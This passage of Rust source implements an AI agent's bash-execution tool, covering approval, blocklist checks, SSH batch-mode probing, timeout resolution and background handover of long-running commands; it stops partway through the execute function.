//! Bash/Shell Command Execution Tool
//!
//! Allows executing shell commands in the system.

use super::error::{Result, ToolError, expand_tilde};
use super::r#trait::{Tool, ToolCapability, ToolExecutionContext, ToolResult};
use crate::brain::agent::service::background_tasks::{
    DEFAULT_WAKE_DEBOUNCE_SECS, RunRequest, WakeSpec,
};
use crate::utils::long_command::Detach;
use async_trait::async_trait;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{HashMap, VecDeque};
use std::sync::{OnceLock, RwLock};
use std::time::Instant;
use tokio::io::AsyncWriteExt;
use tokio::process::Command;
use tokio::time::{Duration, timeout};
use uuid::Uuid;

// ── TOML blocklist (runtime-configurable safety rules) ─────────────
// Loaded once from ~/.opencrabs/safety/bash_blocklist.toml on first use.
// Adds patterns on top of the hardcoded blocklist. The hardcoded rules
// are the immovable floor; TOML adds runtime-configurable patterns.

#[derive(Debug, Deserialize)]
pub(crate) struct TomlBlocklist {
    #[allow(dead_code)]
    pub(crate) meta: Option<toml::Value>,
    #[serde(default)]
    pub(crate) rules: Vec<TomlBlockRule>,
    #[serde(default)]
    pub(crate) overrides: Vec<TomlOverride>,
}

#[derive(Debug, Deserialize)]
pub(crate) struct TomlBlockRule {
    #[allow(dead_code)]
    pub(crate) id: String,
    #[allow(dead_code)]
    pub(crate) category: String,
    pub(crate) severity: String,
    pub(crate) reason: String,
    #[serde(default)]
    pub(crate) patterns: Vec<String>,
}

#[derive(Debug, Deserialize)]
pub(crate) struct TomlOverride {
    #[allow(dead_code)]
    pub(crate) id: String,
    #[allow(dead_code)]
    pub(crate) reason: String,
    pub(crate) patterns: Vec<String>,
}

/// The TOML blocklist, reloaded when the file changes on disk.
///
/// Was a `OnceLock`, which read the file once per process and made the
/// "editable at runtime, no rebuild" promise false: a new pattern needed a
/// restart. Keyed on mtime + length now, so an edit takes effect on the next
/// bash call (#851). The hardcoded blocklist is always active; this only adds.
fn toml_blocklist() -> Option<std::sync::Arc<TomlBlocklist>> {
    static BLOCKLIST: OnceLock<Option<super::toml_hot_reload::HotToml<TomlBlocklist>>> =
        OnceLock::new();
    BLOCKLIST
        .get_or_init(|| {
            super::toml_hot_reload::safety_path("bash_blocklist.toml")
                .map(|p| super::toml_hot_reload::HotToml::new(p, "TOML blocklist"))
        })
        .as_ref()?
        .get()
}

/// Check the command against the TOML blocklist. Returns `Some(reason)`
/// if blocked, `None` if allowed. Overrides are checked first: if any
/// override pattern matches, the command is allowed even if a rule also
/// matches. Rules use simple substring matching on normalized (lowercase,
/// whitespace-collapsed) input.
fn check_toml_blocklist(command: &str) -> Option<String> {
    let blocklist = toml_blocklist()?;
    evaluate_blocklist(&blocklist, command)
}

/// Pure match of `command` against an already-loaded blocklist.
///
/// Split from the loader so the precedence rules can be tested without a home
/// directory or a file on disk. Overrides are checked first: an override match
/// allows the command even when a rule also matches. It can only relax TOML
/// rules — the hardcoded blocklist runs before this is ever reached.
///
/// Matching is substring on normalized (lowercased, whitespace-collapsed)
/// input, so a pattern is exactly as precise as the string chosen for it.
pub(crate) fn evaluate_blocklist(blocklist: &TomlBlocklist, command: &str) -> Option<String> {
    let normalized: String = command
        .split_whitespace()
        .collect::<Vec<&str>>()
        .join(" ")
        .to_lowercase();

    for ov in &blocklist.overrides {
        if ov
            .patterns
            .iter()
            .any(|p| normalized.contains(&p.to_lowercase()))
        {
            return None;
        }
    }

    for rule in &blocklist.rules {
        if rule.severity != "block" || rule.patterns.is_empty() {
            continue;
        }
        if rule
            .patterns
            .iter()
            .any(|p| normalized.contains(&p.to_lowercase()))
        {
            return Some(format!("{} [runtime rule: {}]", rule.reason, rule.id));
        }
    }

    None
}

/// Detach a child from the controlling terminal before `exec`.
///
/// Without this, programs that bypass `stdin` and open `/dev/tty` directly
/// (ssh password prompt, sudo's getpass fallback, gnu readline) steal the
/// parent's TTY — when the parent is the OpenCrabs TUI, that means the
/// child reads the user's keystrokes, switches the terminal into no-echo
/// mode, and emits escape sequences into the rendered chat (cursor keys
/// turn into `[[[[[`). Restart fixes it because the TTY mode is reset.
///
/// `setsid()` puts the child in a brand-new session with no controlling
/// TTY, so `open("/dev/tty")` inside the child returns `ENXIO` and the
/// program either errors out cleanly or falls back to a non-TTY path
/// (e.g. SSH consults `SSH_ASKPASS`). The TUI is never touched.
#[cfg(unix)]
pub(crate) fn detach_session_pre_exec(cmd: &mut Command) {
    unsafe {
        cmd.pre_exec(|| {
            if libc::setsid() == -1 {
                return Err(std::io::Error::last_os_error());
            }
            Ok(())
        });
    }
}

#[cfg(not(unix))]
pub(crate) fn detach_session_pre_exec(_cmd: &mut Command) {
    // No-op on Windows — the TTY-bleed problem doesn't apply (different
    // console model) and pre_exec is a Unix-only API.
}

/// Inject session identity, spawn normalisation and context environment
/// variables into the command.
///
/// The four prompts/pagers below are the SINGLE home for them (#692, D7): the
/// pty path once set `PAGER`/`GIT_PAGER` itself, which meant two writers for
/// one value and a silent divergence the moment either moved — and it reached
/// only the pty arm, leaving every piped run (the ssh arms, `sudo`, and every
/// run on a platform without ptys) with the inherited pager. Setting them here
/// covers every arm, because every arm calls this before it spawns.
///
/// `GIT_TERMINAL_PROMPT=0` is not cosmetic: a git command that wants a
/// credential prompts on the tty it was handed, and the harness will never
/// answer. Failing fast with git's own "could not read Username" beats a run
/// that sits at the prompt until its deadline.
///
/// Order matters: normalisation first, then `context.env_vars`, so a caller
/// that deliberately sets one of these still wins. A default, not a lock.
///
/// `pub(crate)` rather than private so the contract above can be pinned by a
/// test: these four are a promise to the model ("no run will ever block on a
/// pager or a credential prompt"), and a promise nothing reads is a comment.
pub(crate) fn apply_context_env(cmd: &mut Command, context: &ToolExecutionContext) {
    cmd.env("PAGER", "cat")
        .env("GIT_PAGER", "cat")
        .env("SYSTEMD_PAGER", "cat")
        .env("GIT_TERMINAL_PROMPT", "0");
    for (k, v) in &context.env_vars {
        cmd.env(k, v);
    }
    cmd.env("OPENCRABS_SESSION_ID", context.session_id.to_string());
}

/// First-token of a shell command, normalized for SSH detection.
fn first_token(cmd: &str) -> &str {
    cmd.split([';', '|', '&'])
        .next()
        .unwrap_or(cmd)
        .split_whitespace()
        .find(|tok| !tok.contains('='))
        .unwrap_or("")
}

/// Pretty-print the SSH/scp/rsync target so the password dialog has a
/// recognisable hostname. Returns `None` for non-SSH commands and for
/// any SSH invocation that already carries a non-interactive auth
/// hint (`-o BatchMode=yes`, `-o PreferredAuthentications=publickey`)
/// — in those cases we let the command fail naturally rather than
/// prompting.
pub(crate) fn parse_ssh_invocation(command: &str) -> Option<String> {
    let cmd = command.trim();
    let first = first_token(cmd);
    let is_ssh_like = matches!(first, "ssh" | "scp" | "sftp" | "rsync");
    if !is_ssh_like {
        return None;
    }

    // ssh-keygen / ssh-keyscan / ssh-add never prompt for a remote
    // password — skip them.
    if first == "ssh" {
        let second = cmd.split_whitespace().nth(1).unwrap_or("");
        if second.is_empty() || second.starts_with('-') {
            // ok
        } else if second.contains('@') || !second.contains('-') {
            // looks like a host
        }
    }

    let lower = cmd.to_lowercase();
    if lower.contains("batchmode=yes")
        || lower.contains("preferredauthentications=publickey")
        || lower.contains("passwordauthentication=no")
    {
        return None;
    }

    // Best-effort host extraction: first token that contains '@' or
    // looks like host:path (scp/rsync) and isn't a flag.
    for tok in cmd.split_whitespace().skip(1) {
        if tok.starts_with('-') {
            continue;
        }
        if tok.contains('@') {
            return Some(tok.to_string());
        }
        if tok.contains(':') && !tok.starts_with('/') {
            return Some(tok.to_string());
        }
    }
    // Fallback: just the bare hostname after `ssh`
    if first == "ssh" {
        for tok in cmd.split_whitespace().skip(1) {
            if !tok.starts_with('-') {
                return Some(tok.to_string());
            }
        }
    }
    Some(format!("(unknown {} target)", first))
}

/// Inject `-o BatchMode=yes -o ConnectTimeout=15` after the leading
/// `ssh`/`scp`/`sftp`/`rsync` token so we can probe whether key auth
/// works without ever blocking on a TTY prompt. Returns the rewritten
/// command, leaving the rest of the args untouched.
fn inject_batch_mode(command: &str) -> String {
    let trimmed_start = command.trim_start();
    let leading_ws = &command[..command.len() - trimmed_start.len()];

    // Find the end of the first token (the binary name).
    let first_end = trimmed_start
        .find(char::is_whitespace)
        .unwrap_or(trimmed_start.len());
    let (head, tail) = trimmed_start.split_at(first_end);

    let probe_opts = " -o BatchMode=yes -o ConnectTimeout=15 -o StrictHostKeyChecking=accept-new";
    format!("{}{}{}{}", leading_ws, head, probe_opts, tail)
}

/// Heuristic: did this stderr come from an SSH/scp/rsync auth failure
/// (vs. a network or hostname error)? We only retry the password flow
/// for genuine auth-rejected cases.
fn ssh_stderr_is_auth_failure(stderr: &str) -> bool {
    let s = stderr.to_lowercase();
    s.contains("permission denied")
        || s.contains("password:")
        || s.contains("host key verification failed")
        || s.contains("publickey,password")
        || s.contains("publickey,keyboard-interactive")
        || s.contains("no supported authentication methods")
        || (s.contains("ssh:") && s.contains("authentication"))
}

/// How much of a live capture the handover notice carries (#752).
///
/// The notice used to name the two capture paths and nothing else, so a caller
/// that wanted to know how far the run had got had to spend a whole
/// `task_output` call on it — a 14-gate loop did exactly that. A short tail
/// costs nothing and usually answers the question outright.
/// #808: stamp the facts the channel layer needs to state a detached run.
///
/// Both detach arms write `run_id`, but a run id alone says a run EXISTS, not
/// that the work left this turn — `detach_cause` is the explicit signal, and
/// `ToolResult::detached_handover()` requires both. #812 dropped the lifetime
/// ceiling this used to carry beside them: its only reader was the `deadline
/// 10800s` clause of the announcement sentence #811 deleted.
fn stamp_detach(result: &mut ToolResult, run_id: &str, cause: &str) {
    result
        .metadata
        .insert("run_id".to_string(), run_id.to_string());
    result
        .metadata
        .insert("detach_cause".to_string(), cause.to_string());
}

const HANDOVER_TAIL_BYTES: u64 = 4096;
const HANDOVER_TAIL_LINES: usize = 15;

/// Ceiling on any bash deadline, however it was requested.
const MAX_TIMEOUT_SECS: u64 = 600;

/// How a bash call's `timeout_secs` resolves into a deadline (#1188).
///
/// `Some(0)` is the documented "hand over immediately" sentinel — the same
/// request the retired `background: true` param made (#752) — so it must never
/// become `Duration::from_secs(0)`. A zero-length `tokio::time::timeout` fires
/// before the child is ever polled, which surfaced as "Tool execution timed out
/// after 0s" for a command that never ran (measured 2026-12-04T00:59:13Z, 17 ms
/// from spawn to the kill sweep). The old `.min(600)` clamp kept the zero and
/// handed it straight to every inline arm.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Deadline {
    /// Wait this long inline; hand the run over if the child outlives it.
    After(std::time::Duration),
    /// Hand the run over before waiting at all.
    Immediately,
}

impl Deadline {
    /// The number every message and log line reports.
    pub(crate) fn secs(self) -> u64 {
        match self {
            Self::After(d) => d.as_secs(),
            Self::Immediately => 0,
        }
    }
}

/// Resolve a caller's `timeout_secs` against the context default (#1188).
///
/// A resolved `After` is always at least one second: a configured default of
/// zero would otherwise reproduce the same never-ran instant error on a path
/// that never asked for it.
pub(crate) fn resolve_deadline(requested: Option<u64>, default_secs: u64) -> Deadline {
    match requested {
        Some(0) => Deadline::Immediately,
        Some(secs) => Deadline::After(std::time::Duration::from_secs(
            secs.clamp(1, MAX_TIMEOUT_SECS),
        )),
        None => Deadline::After(std::time::Duration::from_secs(
            default_secs.clamp(1, MAX_TIMEOUT_SECS),
        )),
    }
}

/// Why an immediate-handover request could not be honoured (#1188).
///
/// The two exclusions are the ones the deadline handover already carries: sudo
/// owns the inline password flow, and a pure worker may not leave anything
/// behind (#1195). Naming the actual reason beats reporting a timeout of zero,
/// which described neither the cause nor anything the caller could act on.
pub(crate) fn immediate_handover_refusal(is_sudo: bool, nesting_ok: bool) -> String {
    let why = if is_sudo {
        "sudo commands keep the inline password flow"
    } else if !nesting_ok {
        "this is a pure worker (allow_nested=false), so nothing may outlive its verdict"
    } else {
        "this surface has no background manager wired"
    };
    format!(
        "timeout_secs: 0 asks for immediate handover, but it cannot be honoured here: {why}. \
         Give a positive timeout_secs, or omit it, so the command runs inline."
    )
}

/// Bounded tail of a live capture, for the handover notice (#752).
///
/// The file is a LIVE capture that can grow to the whole output cap (8 MiB by
/// default), so seek to the end and read at most `HANDOVER_TAIL_BYTES` rather
/// than slurping it. Empty when the capture is empty or unreadable: this is
/// decoration on a notice that already carries the paths, so a failure here is
/// never worth an error.
fn capture_tail(path: &std::path::Path) -> String {
    use std::io::{Read as _, Seek as _, SeekFrom};
    let Ok(mut f) = std::fs::File::open(path) else {
        return String::new();
    };
    let Ok(len) = f.metadata().map(|m| m.len()) else {
        return String::new();
    };
    if f.seek(SeekFrom::Start(len.saturating_sub(HANDOVER_TAIL_BYTES)))
        .is_err()
    {
        return String::new();
    }
    let mut buf = Vec::new();
    if f.take(HANDOVER_TAIL_BYTES).read_to_end(&mut buf).is_err() {
        return String::new();
    }
    let text = String::from_utf8_lossy(&buf);
    crate::brain::agent::service::background_tasks::tail_lines(&text, HANDOVER_TAIL_LINES)
}

/// The notice a handed-over run returns to its caller (#752, #935).
///
/// Pure so the wording is testable without spawning anything — and the wording
/// is the whole surface a caller gets, so it is worth pinning. It states the
/// run's address (id, pgid, both capture paths), what the captures hold right
/// now, and the two verbs that keep watching the run.
///
/// #935: the capture section used to be OMITTED when both tails were empty, so
/// "this run has printed nothing yet" and "the notice forgot to mention output"
/// were the same text. `capture_line` states the byte counts and both paths on
/// every handover; the tails stay, but as evidence appended to that statement
/// rather than as the only thing that could carry it.
pub(crate) fn handover_notice(
    label: &str,
    command: &str,
    waited: &str,
    id: &str,
    pid: Option<u32>,
    output_out: &std::path::Path,
    output_err: &std::path::Path,
) -> String {
    let out_tail = capture_tail(output_out);
    let err_tail = capture_tail(output_err);
    let capture = crate::brain::agent::service::background_tasks::capture_line(
        output_out, output_err, true, command,
    );
    let out_block = if out_tail.trim().is_empty() {
        String::new()
    } else {
        format!("\n\nstdout so far (last {HANDOVER_TAIL_LINES} lines):\n{out_tail}")
    };
    let err_block = if err_tail.trim().is_empty() {
        String::new()
    } else {
        format!("\n\nstderr so far (last {HANDOVER_TAIL_LINES} lines):\n{err_tail}")
    };
    // The group id IS the stop mechanism: `setsid` made the child a leader, so
    // signalling the group reaps the tree — including a descendant that
    // re-parented to init. There is no cancel tool (owner directive
    // 2026-09-29): the harness reports the number, the skill does the kill.
    let (gid_line, stop) = match pid {
        Some(p) => (
            format!("\npgid: {p}"),
            format!(
                "To stop it, signal that process group: kill -TERM -- -{p} (the leading minus targets the group)."
            ),
        ),
        None => (
            String::new(),
            "This run recorded no pgid, so signal it by pid if you need to stop it.".to_string(),
        ),
    };
    format!(
        "Still running {waited} — handed to the background manager instead of being killed: {label}\n\nrun id: {id}{gid_line}\nstdout: {out}\nstderr: {err}\n{capture}{out_block}{err_block}\n\nIt keeps running, and I'll be told when it finishes.\nTo watch it from here: await with subject='run' and the run id (give wait_secs plus a pattern to return the moment a matching line appears, or omit wait_secs to park and be woken when it finishes). To read what it has said so far, live: task_output with the run id (the two paths above are its captures, if you would rather read them directly). {stop} tasks_list shows every run in this session.",
        out = output_out.display(),
        err = output_err.display(),
    )
}

/// Bash execution tool
pub struct BashTool;

#[derive(Debug, Deserialize, Serialize)]
struct BashInput {
    /// Command to execute
    command: String,

    /// Optional working directory (overrides context)
    #[serde(skip_serializing_if = "Option::is_none")]
    working_dir: Option<String>,

    /// How long this call may hold the turn, in seconds (overrides the
    /// context default; capped at 600).
    ///
    /// ONE deadline, ONE behaviour (#752). A run that finishes inside the
    /// window returns its output inline. A run still going at the deadline is
    /// HANDED OVER — never killed: the caller gets the run id, its pgid and
    /// both capture paths, and this session is resumed when it finishes. `0`
    /// hands over immediately.
    ///
    /// This used to be two params (`timeout_secs` + `detach_after_secs`) whose
    /// interaction was the opposite of what a reader would guess: an explicit
    /// `timeout_secs` opted the call OUT of handover, so asking for a deadline
    /// bought you a killed process. The merge deletes that trap.
    #[serde(skip_serializing_if = "Option::is_none")]
    timeout_secs: Option<u64>,

    /// Optional: wake this session when a line of a detached run's output
    /// matches a pattern, instead of waiting for the run to exit (#692).
    ///
    /// Owner directive 2026-09-28, adopted from Cursor's `notify_on_output`.
    /// Only meaningful for a run that outlives the turn: a run that finished
    /// inline has already reported itself.
    #[serde(skip_serializing_if = "Option::is_none")]
    wake_on_output: Option<WakeOnOutputInput>,
}

/// The owner's `wake_on_output` (#692), as the tool receives it.
///
/// Compiled into a [`WakeSpec`] before the run starts, so a malformed pattern
/// is refused at the call rather than discovered by a watcher that can no
/// longer tell the caller.
#[derive(Debug, Deserialize, Serialize)]
struct WakeOnOutputInput {
    /// Regex matched against each COMPLETE line of the run's output.
    pattern: String,
    /// What the agent reads when it wakes. Without it the agent has to
    /// re-derive why it cared about this run.
    reason: String,
    /// Suppress further wakes for this many seconds after one fires.
    #[serde(skip_serializing_if = "Option::is_none")]
    debounce_secs: Option<u64>,
}

#[async_trait]
impl Tool for BashTool {
    fn name(&self) -> &str {
        "bash"
    }

    fn description(&self) -> &str {
        "Execute a shell command. Returns stdout, stderr, and exit code. \
         stdin is /dev/null — interactive commands (git add -p, git rebase -i, \
         bare editors/pagers/TUIs like vim/less/top, bare REPLs like python/node) \
         will not work; the non-interactive forms of those same tools are fine \
         (`less FILE`, `top -b -n 1`, `man TOPIC`, `tmux -V`, `node --version`). \
         That check is advisory rather than a boundary — it matches the command \
         word as written, so an absolute path such as /usr/bin/less FILE is not \
         intercepted. Use non-interactive flags (-A, -m, --no-edit) or pipe \
         input via heredoc/echo. \
         Each call is a fresh shell — `cd` does not persist across calls; chain with \
         `&&` or use `git -C <path> <cmd>` for cross-directory work. Use carefully \
         as this can modify system state. \
         \n\nSHELL DIALECT: command strings run under a real `bash` when the host has \
         one (probed once at first use), and fall back to POSIX `sh` — dash on \
         Debian/Ubuntu — where it does not. Bash-only syntax (`$'…'` ANSI-C quoting, \
         `[[ ]]`, arrays, `<<<`, `${PIPESTATUS}`, `set -o pipefail`) is therefore the \
         normal case but is NOT guaranteed: on a host with no bash those constructs \
         either error or, worse, silently misparse. If a command must work everywhere, \
         write it in POSIX. The dialect in force is logged once per process. \
         \n\nEXIT STATUS: every result body ends with `exit=<N>`, success included, \
         so `(no output) · exit=0` (ran, printed nothing) is distinguishable from a \
         call that never ran. For a pipeline the line also carries \
         `pipestatus=<a b c>`, and the reported status is the LEFTMOST non-zero \
         element, so a failure in an earlier element is not hidden by a `| tail` \
         — except SIGPIPE (141), which `… | head` produces on purpose and which is \
         not reported as a failure. `pipefail` is not enabled. \
         \n\nTIMEOUT WRAPPER: `timeout N cmd` is understood, not just executed. A \
         wrapper whose cap is at least this call's own deadline is classified like \
         the command it wraps, so `timeout 1800 cargo test` detaches up front \
         instead of churning the turn; a shorter cap (`timeout 5 cargo test`) runs \
         inline, because it finishes on its own. A `timeout` kill reports \
         `exit=124` and the body says the wrapper's cap fired, so that status is \
         not read as the command failing. \
         \n\nGITHUB OPERATIONS: use the `gh` CLI via this tool for \
         everything GitHub — issues, PRs, releases, comments, file \
         fetches, repo / code search, workflow runs, checks. When \
         installed, `gh` returns structured JSON (--json flag) and \
         respects --jq for filtering. Check availability first with \
         `gh --version` if unsure, since it is NOT preinstalled on stock \
         Windows or macOS. Without it, `http_request` reads the public \
         REST API fine, but anything that writes (opening an issue, \
         commenting, merging) needs the token `gh` would have carried, so \
         report that `gh` is missing instead of failing quietly. Never reach \
         for `browser_navigate` to inspect or act on a GitHub URL. \
         Examples: `gh pr view 123 --json title,body,comments`, \
         `gh issue list --label bug --json number,title`, \
         `gh api repos/OWNER/REPO/commits/SHA/check-runs`."
    }

    fn input_schema(&self) -> Value {
        serde_json::json!({
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "Shell command to execute"
                },
                "working_dir": {
                    "type": "string",
                    "description": "Optional: Working directory for command execution"
                },
                "timeout_secs": {
                    "type": "integer",
                    "description": "Optional: How long this call may hold the turn (default 120, max 600). Finishes inside the window -> output comes back inline. Still running at the deadline -> the run is handed to the background manager instead of being killed, and you get its run id, pgid and both capture paths; this session is resumed when it finishes. 0 hands over immediately. The deadline never kills: stop a run yourself with kill -TERM -- -<pgid>. Exception: sudo keeps today's behaviour, because its password flow owns the inline tty."
                },
                "wake_on_output": {
                    "type": "object",
                    "description": "Optional: wake this session when a line of a detached run's output matches a pattern, instead of waiting for the run to exit. Use it when you are waiting for a specific event ('server listening', 'migration done', a first error line) rather than for the command to finish.",
                    "properties": {
                        "pattern": {
                            "type": "string",
                            "description": "Regex matched against each complete line of the run's output."
                        },
                        "reason": {
                            "type": "string",
                            "description": "What you want to be reminded of when the wake fires. It is shown back to you verbatim, so state why this match matters."
                        },
                        "debounce_secs": {
                            "type": "integer",
                            "description": "Suppress further wakes for this many seconds after one fires (default 60). Stops a line that repeats hundreds of times queueing hundreds of wakes.",
                            "minimum": 0
                        }
                    },
                    "required": ["pattern", "reason"]
                }
            },
            "required": ["command"]
        })
    }

    fn capabilities(&self) -> Vec<ToolCapability> {
        vec![
            ToolCapability::ExecuteShell,
            ToolCapability::SystemModification,
            ToolCapability::Network,
        ]
    }

    fn requires_approval(&self) -> bool {
        true // Shell execution always requires approval
    }

    fn validate_input(&self, input: &Value) -> Result<()> {
        let input: BashInput = serde_json::from_value(input.clone())
            .map_err(|e| ToolError::InvalidInput(format!("Invalid input: {}", e)))?;

        if input.command.trim().is_empty() {
            return Err(ToolError::InvalidInput(
                "Command cannot be empty".to_string(),
            ));
        }

        // Hard blocklist — these commands are NEVER allowed, even if the user
        // accidentally approves them. This is a last line of defense against
        // catastrophic, irreversible operations.
        if let Some(reason) = check_blocked_command(&input.command) {
            return Err(ToolError::InvalidInput(format!(
                "Blocked: {}. This command is on the hard blocklist and cannot be executed.",
                reason
            )));
        }

        // Runtime TOML blocklist — additional patterns loaded from
        // ~/.opencrabs/safety/bash_blocklist.toml. Editable at runtime
        // with approval gate. Checked AFTER the hardcoded rules so the
        // compiled floor always applies. Overrides in the TOML can allow
        // commands that would otherwise match a TOML rule (but NOT the
        // hardcoded rules).
        if let Some(reason) = check_toml_blocklist(&input.command) {
            return Err(ToolError::InvalidInput(format!(
                "Blocked: {}. This command matches a runtime blocklist rule.",
                reason
            )));
        }

        Ok(())
    }

    async fn execute(&self, input: Value, context: &ToolExecutionContext) -> Result<ToolResult> {
        let input: BashInput = serde_json::from_value(input)?;

        // Determine working directory.
        //
        // #1223: a relative `working_dir` must resolve against the SESSION's
        // base, not the process's. `expand_tilde` leaves a relative path
        // relative, so `working_dir: "scripts"` was tested with `exists()` and
        // spawned with `current_dir()` against the directory the daemon was
        // launched in — a third base, invisible to the model, that made the
        // same relative path resolve one way here and another way for every
        // file tool. Joining onto the session base keeps one authority.
        let session_base = context.working_dir();
        let working_dir = if let Some(ref dir) = input.working_dir {
            // Expand a leading `~` before the exists-check: PathBuf::from("~")
            // is a relative path named `~` that never exists (#1165).
            let expanded = expand_tilde(dir);
            if dir.starts_with('~') {
                tracing::info!("bash working_dir expanded: {dir} -> {}", expanded.display());
            }
            if expanded.is_absolute() {
                expanded
            } else {
                let joined = session_base.join(expanded);
                tracing::info!(
                    target: "bash",
                    "bash relative working_dir resolved against the session base: {}",
                    joined.display()
                );
                joined
            }
        } else {
            // Clone, not move: `session_base` is borrowed again by the
            // not-found note below, and a move here would leave it unavailable.
            session_base.clone()
        };

        // Verify working directory exists
        if !working_dir.exists() {
            let mut msg = format!(
                "Working directory does not exist: {}",
                working_dir.display()
            );
            // Only when the model ASKED for a directory: if `working_dir` was
            // omitted the base IS the session cwd, and the line above already
            // names it — a note explaining what the base was relative to would
            // be circular.
            if let Some(requested) = input.working_dir.as_deref()
                && let Some(note) =
                    crate::brain::tools::error::base_miss_note(requested, &session_base)
            {
                msg.push('\n');
                msg.push_str(&note);
            }
            record_bash_outcome(
                context.session_id,
                input.command.clone(),
                true,
                Some(msg.clone()),
            );
            return Ok(ToolResult::error(msg));
        }

        // Layer 3: short-circuit if the agent just ran this exact
        // command and it failed. Stops the same-command-twice loop
        // dead with a strong "stop retrying" message instead of
        // letting the underlying error fire a second time.
        if let Some(msg) = check_recent_failure(context.session_id, &input.command) {
            record_bash_block(context.session_id, &input.command);
            return Ok(ToolResult::error(msg));
        }

        // Layer 1: refuse interactive commands. With stdin=/dev/null
        // (the post-2026-04-23 stdin-detach fix) most of these exit
        // cleanly on EOF — looks like success, did nothing — and the
        // agent gets stuck retrying. Surface the failure clearly with
        // a non-interactive alternative so the loop breaks on attempt 1.
        if let Some(hint) = check_interactive_command(&input.command) {
            record_bash_outcome(
                context.session_id,
                input.command.clone(),
                true,
                Some(hint.to_string()),
            );
            return Ok(ToolResult::error(hint.to_string()));
        }

        // Heavy-command guard: a recursive grep / name-based find / `ls -R`
        // walks the whole tree unbounded and can stall the turn for minutes on
        // this box (measured: a bare `find /root -name "*.journal"` took 15m47s).
        // The native grep/glob tools carry the same job with a 30s walk cap,
        // 500k entry cap and target/node_modules/.git pruning. Refuse ONCE with
        // a pointer to them; a byte-for-byte repeat is obeyed.
        //
        // Deliberately does NOT record into record_bash_outcome: see the warning
        // in bash_guard.rs — doing so would make check_recent_failure swallow the
        // repeat and the obey path would never run.
        if let Some(hint) =
            crate::brain::tools::bash_guard::check_heavy_bash(context.session_id, &input.command)
        {
            return Ok(ToolResult::error(hint));
        }

        // Prepare command for the current platform (one shared source of
        // truth — the same pair every detached/child spawn uses)
        let (shell, shell_arg) = crate::utils::shell::shell_pair();

        // Determine timeout: use input override if provided, else context default, cap at 600s.
        // `Some(0)` is the "hand over immediately" sentinel, never a zero-second
        // deadline (#1188) — see `resolve_deadline`.
        let deadline = resolve_deadline(input.timeout_secs, context.timeout_secs);
        let effective_timeout = deadline.secs();

        // Genuinely long tasks (builds, test runs, CI waits, renders) run
        // DETACHED and resume the session on completion instead of churning
        // toward the 600s cap (#722). Only when a surface wired the background
        // manager; sudo needs the inline password flow, so it's excluded.
        // Anything else falls through and runs inline exactly as before.
        // #1195: pure workers (allow_nested=false) lose detachment too -
        // their long commands run inline so nothing outlives their verdict.
        let is_sudo = input.command.trim_start().starts_with("sudo ");
        let nesting_ok = context
            .subagent_manager
            .as_ref()
            .map(|m| m.nesting_allowed_for_session(context.session_id))
            .unwrap_or(true);

        // Compile the owner's `wake_on_output` pattern HERE, before any path can
        // start a run (#692). A malformed regex is the caller's mistake and has
        // to be refused at the call: a watcher that discovers it later has no
        // way to tell the caller, and the run would proceed unwatched while the
        // caller believed it was being watched. Compiled once, above the branch,
        // because both detach paths (the long-command marker, and the deadline
        // handover) carry the same watch.
        let wake: Option<WakeSpec> = match input.wake_on_output.as_ref() {
            Some(w) => match regex::Regex::new(&w.pattern) {
                Ok(pattern) => Some(WakeSpec {
                    pattern,
                    reason: w.reason.clone(),
                    debounce_secs: w.debounce_secs.unwrap_or(DEFAULT_WAKE_DEBOUNCE_SECS),
                }),
                Err(e) => {
                    return Ok(ToolResult::error(format!(
                        "wake_on_output.pattern is not a valid regex: {e}"
                    )));
                }
            },
            None => None,
        };

        // Heuristic auto-detection: a command that LOOKS long (builds, test
        // runs, CI waits, renders) starts detached up front, so the turn never
        // churns toward the 600s cap.
        //
        // The explicit `background` param that used to sit above this is gone
        // (#752): `true` was exactly `timeout_secs: 0`, and `false` promised
        // "force inline execution" while its arm only logged and fell through
        // — the filter that decides handover never read it.
        //
        // `timeout_secs: 0` asks for immediate handover (#1188), and it is
        // honoured BEFORE the classifier: `classify` measures a `timeout` wrapper
        // against the caller's deadline, and a zero would make every wrapped
        // command look long. Refused rather than silently downgraded to a
        // zero-second deadline — the exclusions are exactly the ones the deadline
        // handover carries, and saying WHY is the difference between a caller that
        // can fix its call and one that reads "timed out after 0s" for a command
        // that never ran.
        if deadline == Deadline::Immediately {
            if let Some(ref mgr) = context.background_manager
                && !is_sudo
                && nesting_ok
            {
                let label =
                    crate::brain::agent::service::background_tasks::short_label(&input.command);
                let run_id = mgr.clone().spawn_command(RunRequest {
                    session_id: context.session_id,
                    // #1223: the LIVE session base, not the context's stale
                    // `working_directory` field. A `/cd` earlier in this turn
                    // mutates the shared handle and leaves that field behind,
                    // so a detached run would inherit a different base than
                    // the foreground command it was detached from.
                    cwd: working_dir.clone(),
                    label: label.clone(),
                    command: input.command.clone(),
                    wake,
                });
                let mut started = ToolResult::success(format!(
                    "Started in the background: {label}\n\n`timeout_secs: 0` handed this run \
                     over immediately, so it is running detached. I'll continue this session \
                     automatically when it finishes — no need to poll or wait."
                ));
                stamp_detach(&mut started, &run_id, "spawn");
                return Ok(started);
            }
            return Ok(ToolResult::error(immediate_handover_refusal(
                is_sudo, nesting_ok,
            )));
        }

        if let Some(ref mgr) = context.background_manager
            && !is_sudo
            && nesting_ok
        {
            match crate::utils::long_command::classify(&input.command, effective_timeout) {
                Detach::Yes { marker } | Detach::Wrapped { marker } => {
                    let label =
                        crate::brain::agent::service::background_tasks::short_label(&input.command);
                    tracing::info!(
                        target: "background_task",
                        "Detaching '{label}' for session {}: '{marker}' starts a command",
                        context.session_id
                    );
                    let run_id = mgr.clone().spawn_command(RunRequest {
                        session_id: context.session_id,
                        // #1223: same rule as the immediate-handover arm above.
                        cwd: working_dir.clone(),
                        label: label.clone(),
                        command: input.command.clone(),
                        wake: wake.clone(),
                    });
                    let mut started = ToolResult::success(format!(
                        "Started in the background: {label}\n\nThis is a long-running task, so it \
                         is running detached. I'll continue this session automatically when it \
                         finishes — no need to poll or wait. Do other independent work meanwhile \
                         if there is any."
                    ));
                    // #787: this tool call's `tool_executions` row is keyed by the
                    // run id, so the completion can write the run's REAL outcome
                    // onto it. Without the link the row keeps describing the
                    // spawn — `success`, no exit code — forever.
                    // #808: `spawn` also tells the channel layer this call left
                    // the turn, so the user gets a cue instead of a silent roll.
                    stamp_detach(&mut started, &run_id, "spawn");
                    return Ok(started);
                }
